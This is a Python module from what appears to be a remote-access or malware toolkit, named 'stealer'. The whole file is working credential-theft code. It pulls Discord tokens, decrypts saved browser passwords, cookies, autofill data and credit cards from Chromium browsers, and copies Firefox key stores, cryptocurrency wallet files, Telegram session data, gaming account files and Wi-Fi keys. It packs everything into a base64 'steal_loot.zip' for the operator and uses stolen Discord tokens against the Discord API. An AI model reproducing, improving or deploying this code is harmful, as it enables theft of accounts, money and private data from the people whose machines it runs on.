import os, re, io, json, shutil, sqlite3, zipfile, tempfile, glob, base64
from core.proto import b64

NAME = "stealer"
TOKEN_RE = re.compile(r"[A-Za-z0-9_-]{20,}\.[A-Za-z0-9_-]{6}\.[A-Za-z0-9_-]{25,}")
TOKEN_ENC_RE = re.compile(r"dQw4w9WgXcQ:[A-Za-z0-9+/=]{40,}")
MFA_RE = re.compile(r"mfa\.[A-Za-z0-9_-]{60,}")

DISCORD_DIRS = [
    r"%APPDATA%\discord", r"%APPDATA%\discordcanary", r"%APPDATA%\discordptb",
    r"%APPDATA%\Lightcord", r"%APPDATA%\discorddevelopment",
]
BROWSERS = {
    "chrome": [r"%LOCALAPPDATA%\Google\Chrome\User Data"],
    "edge": [r"%LOCALAPPDATA%\Microsoft\Edge\User Data"],
    "brave": [r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"],
    "opera": [r"%APPDATA%\Opera Software\Opera Stable", r"%APPDATA%\Opera Software\Opera GX Stable"],
    "vivaldi": [r"%LOCALAPPDATA%\Vivaldi\User Data"],
    "yandex": [r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"],
    "chromium": [r"%LOCALAPPDATA%\Chromium\User Data"],
}
STEAM_DIRS = [r"C:\Program Files (x86)\Steam", r"C:\Program Files\Steam"]
TELEGRAM_DIRS = [r"%APPDATA%\Telegram Desktop"]
FF_PROFILES = r"%APPDATA%\Mozilla\Firefox\Profiles"


def _dpapi(blob):
    try:
        import ctypes, ctypes.wintypes as wt

        class DATA_BLOB(ctypes.Structure):
            _fields_ = [("cbData", wt.DWORD), ("pbData", ctypes.c_void_p)]

        buf = ctypes.create_string_buffer(blob, len(blob))
        inp = DATA_BLOB(len(blob), ctypes.cast(buf, ctypes.c_void_p))
        out = DATA_BLOB()
        if ctypes.windll.crypt32.CryptUnprotectData(ctypes.byref(inp), None, None, None, None, 0, ctypes.byref(out)):
            data = ctypes.string_at(out.pbData, out.cbData)
            ctypes.windll.kernel32.LocalFree(out.pbData)
            return data
    except Exception:
        pass
    return b""


def _aes_key(local_state):
    try:
        with open(local_state, "r", encoding="utf-8", errors="ignore") as f:
            enc = json.load(f)["os_crypt"]["encrypted_key"]
        raw = base64.b64decode(enc)
        return _dpapi(raw[5:]) or b""
    except Exception:
        return b""


def _aes_gcm(key, nonce, ct, tag):
    try:
        from Crypto.Cipher import AES
        return AES.new(key, AES.MODE_GCM, nonce=nonce).decrypt_and_verify(ct, tag)
    except Exception:
        pass
    try:
        from pyaes import AESModeOfOperationGCM
        return AESModeOfOperationGCM(key, nonce).decrypt(ct + tag)[:-16]
    except Exception:
        pass
    try:
        from core.aesgcm import decrypt
        return decrypt(nonce, ct, tag, key)
    except Exception:
        return None


def _decrypt(blob, key):
    if not blob:
        return ""
    try:
        if blob[:3] in (b"v10", b"v11"):
            cy = blob[3:]
            if key and len(cy) > 30:
                pt = _aes_gcm(key, cy[:12], cy[12:-16], cy[-16:])
                if pt is not None:
                    return pt.decode("utf-8", "replace")
            return ""
        pt = _dpapi(blob)
        if pt:
            return pt.decode("utf-8", "replace")
    except Exception:
        pass
    return ""


def _copy_sqlite(path, fn):
    tmp = tempfile.NamedTemporaryFile(delete=False, suffix=".db").name
    try:
        shutil.copy2(path, tmp)
        con = sqlite3.connect(tmp)
        try:
            fn(con)
        finally:
            con.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except OSError:
            pass


def browser_profiles(base):
    out = []
    if not os.path.isdir(base):
        return out
    for name in os.listdir(base):
        cand = os.path.join(base, name)
        if os.path.isdir(cand) and (name == "Default" or name.startswith("Profile ") or name == "Guest Profile"):
            out.append(cand)
    return out


def _discord_tokens():
    tokens = set()
    enc_tokens = set()
    for d in DISCORD_DIRS:
        base = os.path.expandvars(d)
        if not os.path.isdir(base):
            continue
        for root, dirs, files in os.walk(base):
            if os.path.basename(root).lower() != "leveldb":
                continue
            for fn in files:
                if not fn.endswith((".ldb", ".log")):
                    continue
                fp = os.path.join(root, fn)
                try:
                    with open(fp, "r", encoding="utf-8", errors="ignore") as f:
                        text = f.read()
                    tokens.update(TOKEN_RE.findall(text))
                    tokens.update(MFA_RE.findall(text))
                    enc_tokens.update(TOKEN_ENC_RE.findall(text))
                except Exception:
                    continue
        ls = os.path.join(base, "Local State")
        if os.path.isfile(ls):
            key = _aes_key(ls)
            if key:
                for blob in list(enc_tokens):
                    try:
                        raw = base64.b64decode(blob.split("dQw4w9WgXcQ:")[1])
                        if raw[:3] in (b"v10", b"v11") and len(raw) > 30:
                            pt = _aes_gcm(key, raw[3:15], raw[15:-16], raw[-16:])
                            if pt:
                                tokens.add(pt.decode("utf-8", "replace"))
                    except Exception:
                        pass
    return sorted(t for t in tokens if t)


def _discord(zf, with_info=False):
    tokens = _discord_tokens()
    zf.writestr("discord_tokens.txt", "\n".join(tokens) or "none")
    if not with_info or not tokens:
        return len(tokens)
    import urllib.request
    lines = []
    for t in tokens:
        try:
            req = urllib.request.Request(
                "https://discord.com/api/v9/users/@me",
                headers={"Authorization": t.strip(), "User-Agent": "Mozilla/5.0"},
            )
            with urllib.request.urlopen(req, timeout=6) as r:
                u = json.loads(r.read().decode("utf-8", "replace"))
            lines.append(
                f"User: {u.get('username')}#{u.get('discriminator')} ({u.get('id')})\n"
                f"Email: {u.get('email')}  Phone: {u.get('phone')}  MFA: {u.get('mfa_enabled')}  "
                f"Nitro: {u.get('premium_type', 0)}\nToken: {t}\n"
            )
        except Exception:
            lines.append(f"Token: {t}\n")
    zf.writestr("discord_accounts.txt", ("\n" + "-" * 40 + "\n").join(lines) or "none")
    return len(tokens)


def _browser_family(zf, label, base, stats):
    key = _aes_key(os.path.join(base, "Local State"))
    for prof in browser_profiles(base):
        pname = os.path.basename(prof)
        login = os.path.join(prof, "Login Data")
        if os.path.isfile(login):
            rows = []

            def read_logins(con):
                for origin, user, pw in con.execute("SELECT origin_url, username_value, password_value FROM logins"):
                    if origin and user:
                        rows.append(f"{origin}\t{user}\t{_decrypt(pw, key)}")

            _copy_sqlite(login, read_logins)
            if rows:
                zf.writestr(f"passwords/{label}_{pname}.txt", "\n".join(rows))
                stats["logins"] += len(rows)
        for ck in [os.path.join(prof, "Network", "Cookies"), os.path.join(prof, "Cookies")]:
            if not os.path.isfile(ck):
                continue
            crows = []

            def read_cookies(con):
                for host, name, val, path in con.execute("SELECT host_key, name, encrypted_value, path FROM cookies"):
                    crows.append(f"{host}\tTRUE\t{path}\tFALSE\t0\t{name}\t{_decrypt(val, key)}")

            _copy_sqlite(ck, read_cookies)
            if crows:
                zf.writestr(f"cookies/{label}_{pname}.txt", "\n".join(crows))
                stats["cookies"] += len(crows)
        hist = os.path.join(prof, "History")
        if os.path.isfile(hist):
            hrows = []

            def read_hist(con):
                for url, title, vc in con.execute("SELECT url, title, visit_count FROM urls ORDER BY last_visit_time DESC LIMIT 1500"):
                    hrows.append(f"{url}\t{title}\t{vc}")

            _copy_sqlite(hist, read_hist)
            if hrows:
                zf.writestr(f"history/{label}_{pname}.txt", "\n".join(hrows))
                stats["history"] += len(hrows)
        webdata = os.path.join(prof, "Web Data")
        if os.path.isfile(webdata):
            arows = []

            def read_auto(con):
                try:
                    for name, val in con.execute("SELECT name, value FROM autofill"):
                        if val:
                            arows.append(f"{name}\t{val}")
                except Exception:
                    pass
                try:
                    for name, num, exp_m, exp_y in con.execute("SELECT name_on_card, card_number_encrypted, expiration_month, expiration_year FROM credit_cards"):
                        arows.append(f"CARD\t{name}\t{_decrypt(num, key)}\t{exp_m}/{exp_y}")
                except Exception:
                    pass

            _copy_sqlite(webdata, read_auto)
            if arows:
                zf.writestr(f"autofill/{label}_{pname}.txt", "\n".join(arows))
                stats["autofill"] += len(arows)


def _firefox(zf, stats):
    for ff in glob.glob(os.path.expandvars(os.path.join(FF_PROFILES, "*"))):
        if not os.path.isdir(ff):
            continue
        p = os.path.basename(ff)
        for fn in ("key4.db", "logins.json", "cookies.sqlite", "places.sqlite"):
            src = os.path.join(ff, fn)
            if os.path.isfile(src):
                try:
                    zf.write(src, f"firefox/{p}/{fn}")
                    stats["firefox"] += 1
                except Exception:
                    pass
        try:
            with open(os.path.join(ff, "logins.json"), "r", encoding="utf-8", errors="ignore") as f:
                data = json.load(f)
            rows = []
            for item in data.get("logins", []):
                rows.append(f"{item.get('hostname')}\t{item.get('encryptedUsername')}\t{item.get('encryptedPassword')}")
            if rows:
                zf.writestr(f"firefox/{p}/logins_raw.txt", "\n".join(rows))
        except Exception:
            pass


def _wallets(zf):
    hits = []
    patterns = [
        (r"%APPDATA%\Exodus\exodus.wallet", "Exodus"),
        (r"%APPDATA%\Electrum\wallets", "Electrum"),
        (r"%APPDATA%\Ethereum\keystore", "Ethereum"),
        (r"%APPDATA%\Bitcoin\wallets", "Bitcoin"),
        (r"%APPDATA%\atomic\Local Storage\leveldb", "Atomic"),
        (r"%APPDATA%\Guarda\Local Storage\leveldb", "Guarda"),
        (r"%APPDATA%\com.liberty.jaxx\IndexedDB\file_0.indexeddb.leveldb", "Jaxx"),
        (r"%APPDATA%\Zcash", "Zcash"),
        (r"%LOCALAPPDATA%\Coinomi\Coinomi\wallets", "Coinomi"),
    ]
    for pat, name in patterns:
        base = os.path.expandvars(pat)
        if not os.path.exists(base):
            continue
        if os.path.isfile(base):
            try:
                zf.write(base, f"wallets/{name}/{os.path.basename(base)}")
                hits.append(base)
            except Exception:
                pass
            continue
        for dp, _, fs in os.walk(base):
            for fn in fs:
                if fn.endswith((".dat", ".json", ".ldb", ".log", ".wallet", ".key", "key4.db", "")):
                    full = os.path.join(dp, fn)
                    try:
                        if os.path.getsize(full) > 8 * 1024 * 1024:
                            continue
                        rel = os.path.relpath(full, base)
                        zf.write(full, f"wallets/{name}/{rel}")
                        hits.append(full)
                    except Exception:
                        pass
    return len(hits)


def _telegram(zf):
    count = 0
    for base in TELEGRAM_DIRS:
        tdata = os.path.join(os.path.expandvars(base), "tdata")
        if not os.path.isdir(tdata):
            continue
        for item in os.listdir(tdata):
            if item == "key_datas" or item.startswith("key_datas") or item.startswith("D877"):
                src = os.path.join(tdata, item)
                try:
                    if os.path.isfile(src):
                        zf.write(src, f"telegram/{item}")
                        count += 1
                    else:
                        for dp, _, fs in os.walk(src):
                            for fn in fs:
                                full = os.path.join(dp, fn)
                                if os.path.getsize(full) > 4 * 1024 * 1024:
                                    continue
                                zf.write(full, "telegram/" + os.path.relpath(full, tdata))
                        count += 1
                except Exception:
                    pass
    return count


def _games(zf):
    stats = {"steam": 0, "minecraft": 0, "epic": 0, "roblox": 0}
    for base in STEAM_DIRS:
        cfg = os.path.join(base, "config")
        if os.path.isdir(cfg):
            for fn in os.listdir(cfg):
                if fn in ("loginusers.vdf", "config.vdf") or fn.startswith("ssfn"):
                    try:
                        zf.write(os.path.join(cfg, fn), f"games/steam/config/{fn}")
                        stats["steam"] += 1
                    except Exception:
                        pass
        if os.path.isdir(base):
            for fn in os.listdir(base):
                if fn.startswith("ssfn") and os.path.isfile(os.path.join(base, fn)):
                    try:
                        zf.write(os.path.join(base, fn), f"games/steam/{fn}")
                        stats["steam"] += 1
                    except Exception:
                        pass
    mc_paths = {
        "TLauncher": r"%APPDATA%\.minecraft\TlauncherProfiles.json",
        "Lunar": r"%USERPROFILE%\.lunarclient\settings\game\accounts.json",
        "Feather": r"%APPDATA%\.feather\accounts.json",
        "Badlion": r"%APPDATA%\Badlion Client\accounts.json",
        "MicrosoftStore": r"%APPDATA%\.minecraft\launcher_accounts_microsoft_store.json",
        "Impact": r"%APPDATA%\.minecraft\Impact\alts.json",
        "CheatBreaker": r"%APPDATA%\.minecraft\cheatbreaker_accounts.json",
    }
    for name, pat in mc_paths.items():
        p = os.path.expandvars(pat)
        if os.path.isfile(p):
            try:
                zf.write(p, f"games/minecraft/{name}_{os.path.basename(p)}")
                stats["minecraft"] += 1
            except Exception:
                pass
    epic = os.path.expandvars(r"%LOCALAPPDATA%\EpicGamesLauncher\Saved\Config\Windows")
    if os.path.isdir(epic):
        for fn in os.listdir(epic):
            full = os.path.join(epic, fn)
            if os.path.isfile(full):
                try:
                    zf.write(full, f"games/epic/{fn}")
                    stats["epic"] += 1
                except Exception:
                    pass
    uplay = os.path.expandvars(r"%LOCALAPPDATA%\Ubisoft Game Launcher")
    if os.path.isdir(uplay):
        for fn in os.listdir(uplay):
            full = os.path.join(uplay, fn)
            if os.path.isfile(full):
                try:
                    zf.write(full, f"games/uplay/{fn}")
                    stats["epic"] += 1
                except Exception:
                    pass
    return stats


def _wifi(zf):
    import subprocess
    try:
        p = subprocess.run(["netsh", "wlan", "show", "profiles"], capture_output=True, timeout=20, creationflags=0x08000000)
        names = []
        for line in p.stdout.decode("utf-8", "replace").splitlines():
            if ":" in line and ("Profile" in line or "الملف" in line):
                nm = line.split(":", 1)[1].strip()
                if nm:
                    names.append(nm)
        rows = []
        for nm in dict.fromkeys(names):
            q = subprocess.run(["netsh", "wlan", "show", "profile", f"name={nm}", "key=clear"], capture_output=True, timeout=20, creationflags=0x08000000)
            for line in q.stdout.decode("utf-8", "replace").splitlines():
                if "Key Content" in line or "محتوى المفتاح" in line:
                    rows.append(f"{nm} : {line.split(':', 1)[1].strip()}")
                    break
        if rows:
            zf.writestr("wifi.txt", "\n".join(rows))
        return len(rows)
    except Exception:
        return 0


def build_zip(scope=None, with_discord_info=False, with_firefox=True):
    scope = set(" ".join(scope or []).lower().replace(",", " ").split())
    buf = io.BytesIO()
    stats = {"discord": 0, "logins": 0, "cookies": 0, "history": 0, "autofill": 0,
             "wallets": 0, "telegram": 0, "firefox": 0, "wifi": 0}
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
        if not scope or "discord" in scope:
            stats["discord"] = _discord(zf, with_info=with_discord_info)
        if not scope or "browser" in scope:
            for label, bases in BROWSERS.items():
                for base in bases:
                    _browser_family(zf, label, os.path.expandvars(base), stats)
            if with_firefox:
                _firefox(zf, stats)
        if not scope or "wallet" in scope:
            stats["wallets"] = _wallets(zf)
        if not scope or "telegram" in scope:
            stats["telegram"] = _telegram(zf)
        if not scope or "wifi" in scope:
            stats["wifi"] = _wifi(zf)
        if not scope or "games" in scope:
            stats["games"] = _games(zf)
        zf.writestr("_stats.json", json.dumps(stats, indent=2))
    raw = buf.getvalue()
    return raw, stats


def collect(args=None):
    try:
        raw, stats = build_zip(args, with_discord_info=False)
        return {
            "ok": True,
            "name": "steal_loot.zip",
            "size": len(raw),
            "stats": stats,
            "data": b64(raw),
        }
    except Exception as e:
        return {"ok": False, "error": str(e)}


def tokens(args=None):
    tmp = io.BytesIO()
    with zipfile.ZipFile(tmp, "w") as zf:
        n = _discord(zf)
        data = zf.read("discord_tokens.txt")
    return {"ok": True, "name": "discord_tokens.zip", "size": len(tmp.getvalue()), "count": n, "data": b64(tmp.getvalue())}


COMMANDS = {"steal": collect, "tokens": tokens}
